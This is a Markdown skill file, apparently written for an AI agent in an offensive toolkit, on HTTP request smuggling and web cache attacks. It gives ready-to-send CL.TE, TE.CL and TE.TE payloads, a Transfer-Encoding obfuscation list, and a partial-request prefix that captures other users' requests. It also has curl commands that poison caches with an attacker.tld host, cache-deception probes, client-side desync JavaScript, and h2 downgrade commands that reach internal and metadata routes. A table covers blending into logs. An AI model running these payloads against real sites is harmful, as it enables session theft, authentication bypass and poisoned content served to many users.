---
name: s3x-http-desync-cache
description: HTTP desync and cache attacks — CL.TE, TE.CL, TE.TE, H2.CL, H2.TE smuggling, connection-state desync, request tunnelling, cache poisoning and deception, parameter cloaking, pause-based client-side desync. Use where a CDN and an origin disagree about message boundaries. Skip direct-to-origin hosts with no proxy or cache.
version: 1.0.0
author: Masriyan (sudo3rs)
license: MIT
tags: [request-smuggling, desync, cache-poisoning, h2, cdn, tunneling]
---

# 🧬 HTTP Desync & Cache Attacks

> Two parsers, one byte stream. Everything after that is arithmetic.

## When to use

- Target sits behind CDN + origin (Cloudflare/Akamai/Fastly → nginx/HAProxy/Node).
- Any HTTP/2 fronted host (h2 → h1 downgrade is the modern backbone).
- Cacheable endpoints with unkeyed inputs (headers, cookies, extensions).

## Preconditions

- A CDN or reverse proxy in front of an origin (h2 downgrade is the best case).
- Cacheable endpoints identified, with a low-traffic asset for poisoning.
- A raw socket client (`openssl s_client`, `nc`) — Burp's Repeater mangles CRLF.
- A victim-simulation session (clean private window) for impact proof.

## Rule zero — get the boundary disagreement, not the payload

Desync only exists when the front-end and back-end compute a **different**
`Content-Length` for the same request. Confirm with timing before writing
anything fancy, and only ever assert a finding from a reproducible effect, never
from a status code.

```bash
# classic detector shape — 30s delay means the back-end waited for more bytes
printf 'POST / HTTP/1.1\r\nHost: %s\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nX' "$T" \
  | openssl s_client -quiet -connect "$T:443" -servername "$T" 2>/dev/null
```

Tools that already model the differentials (use them, don't hand-roll all day):
`http2smugl`, `h2csmuggler`, `smuggler.py`, `turbo-intruder` desync templates,
`Burp` "HTTP/1.1 must die" / "HTTP Request Smuggler" extensions.

## The differential classes

| Class | Shape |
|-------|-------|
| **CL.TE** | FE honours `Content-Length`, BE honours `Transfer-Encoding` |
| **TE.CL** | FE honours `TE`, BE honours `CL` |
| **TE.TE** | Both honour `TE`, one is confused by obfuscation |
| **H2.CL** | FE (h2) trusts `content-length` over actual stream framing |
| **H2.TE** | FE (h2) forwards `transfer-encoding: chunked` to an h1 BE which re-parses |
| **CL.0** | BE ignores `Content-Length` entirely — the body becomes the next request |
| **Pause-based CL.0 / client-side desync** | Client stops mid-body; server starts parsing the remainder |

### TE obfuscation ladder (TE.TE)

```
Transfer-Encoding: chunked
Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding: chunked\r\n Transfer-Encoding: x
Transfer-Encoding: identity, chunked
Transfer-Encoding:\tchunked
Transfer-Encoding: chunked\nTransfer-Encoding: chunked
X-Transfer-Encoding: chunked
Transfer-Encoding: CHUNKED
```

## CL.TE — canonical body pair

```http
POST / HTTP/1.1
Host: target
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

FE forwards all 13 bytes, BE consumes `0\r\n\r\n` as end-of-body and treats
`SMUGGLED` as the start of the next request. To *capture* a victim's request,
prefix a partial request instead of a word:

```http
0

GET /admin HTTP/1.1
Host: target
X: 
```
The next real request's first header line completes the smuggled one.

## TE.CL — inverted

```http
POST / HTTP/1.1
Host: target
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0


```
CL is 3 so the FE sends only `8\r\n`, the BE reads chunked `8` bytes.

## H2 downgrade -> access internal paths

With `h2csmuggler`/`http2smugl` against an h2 front that downgrades to h1, a
single connection can be walked to internal-only routes:

```bash
h2csmuggler -u https://$T -x https://$T/internal/metrics
python3 http2smugl.py detect https://$T
```

Targets worth trying: `/admin`, `/internal/*`, `/metrics`, `/_status`, `:8080`
style proxies, cloud metadata *if* the FE has a metadata-side proxy.

## Web cache poisoning

Poison where an unkeyed input is reflected into a cacheable response.

1. Find the cache: `X-Cache: hit`/`Age` deltas, `CF-Cache-Status`. Confirm with a
   cache-buster in the *path*, not the query, then repeat.
2. Find unkeyed inputs: `X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Original-URL`,
   `X-Rewrite-URL`, `Forwarded`, `X-Host`, `X-Forwarded-Port`, `?utm_*`,
   `;param`, `_method`, `Accept-Language`, `Origin`.
3. Poison only if the value lands in a *cacheable* asset (JS bundle, redirect,
   `Link` header, `Content-Type`), not just `X-Cache-Debug`.

```bash
# classic: absolute-URL override hijacks every relative asset on the page
curl -s "https://$T/landing?cb=$RANDOM" -H "X-Forwarded-Host: attacker.tld" -D- | grep -Ei 'x-cache|age|location'
```

**Cache deception** (inverse): trick the cache into storing an authenticated page
as public. Append a static-looking suffix to a dynamic route and check for a
`hit` with an anonymous request:

```bash
curl -s -b a.jar "https://$T/account/profile.css" -D- -o /dev/null | grep -i x-cache
curl -s          "https://$T/account/profile.css" -D- -o /dev/null | grep -i x-cache
```

**Parameter cloaking**: `?a=1&b=2;utm=1` — the cache keys on `a,b`, the origin
parses `utm` too, so a poisoned value survives for other users.

## Client-side desync (pause-based)

Works even without a proxy, straight in a browser:

1. Endpoint that returns early while still reading the body (`POST` to a 302/404).
2. Browser sends the body slowly → server parks the remainder as a new request.
3. In-browser JS does the same, then poisons *the user's own* connection so the
   next request in that tab gets the smuggled response.

```js
fetch('/redirecting-endpoint', { method:'POST', body:'x', mode:'cors' }).then(...)
// then immediately issue the victim request on the same connection
await fetch('/account')
```

## Proving impact without breaking production

| Impact | Proof |
|--------|-------|
| Bypass front-end auth | Smuggled `/admin` returns admin HTML |
| Capture victim headers | Reflected `Cookie:` of the next request |
| Poison all users | `Age: 1..n` + second clean session receives your payload |
| XSS at scale | Poisoned JS asset, loaded in a fresh private window |
| Credential theft | Burp Collaborator hit with the captured session |

Guard rails: never leave a half-smuggled connection open on a shared endpoint
for long; a poisoned *JS* asset is visible to real users, so pick a low-traffic
one and re-verify before you report.

## Telemetry map

| Action | Artifact | Blending |
|--------|----------|----------|
| Detector probes | duplicate `Host` + odd TE, rarely WAF-parsed | 1-2 per host |
| Smuggled GET | request with no matching client | appears in access log as ghost entry |
| Cache poison | `MISS` then `HIT`, `Age` | low-traffic asset, off-peak |
| h2c walk | h2 stream reuse, no new connections | naturally quiet |

## Failure modes

| Symptom | Cause | Fix |
|---------|------|-----|
| Always `200` fast | FE rewrites both headers | try H2.TE / obfuscation ladder |
| Delay only on HTTP/1.1 direct | FE not vulnerable, origin is | go direct to origin IP if in scope |
| `400` on all probes | FE strict, rejects TE | TLS-terminating LB handles it — try h2c |
| Cache never `HIT` | `Set-Cookie` on the route | pick a route without cookies |
| Only *your* session affected | correct — that's client-side desync | gate at connection scope |

## Checklist

- [ ] Boundary differential identified with timing, not guessed
- [ ] Class identified (CL.TE / TE.CL / TE.TE / H2.* / CL.0)
- [ ] Reproducible effect proven (not just a delay)
- [ ] Impact demonstrated read-only (admin HTML, captured header)
- [ ] Cache key confirmed before any poisoning
- [ ] Victim-simulation done in a clean session
- [ ] Payloads saved as raw bytes with CRLF preserved

## Handoff

→ `s3x-auth-token-bypass` (if the smuggle exposed a token), `s3x-covert-exfil`
(tunnelling data), `s3x-c2-infrastructure-opsec` (desync as a covert channel),
`s3x-report-deliverable`.
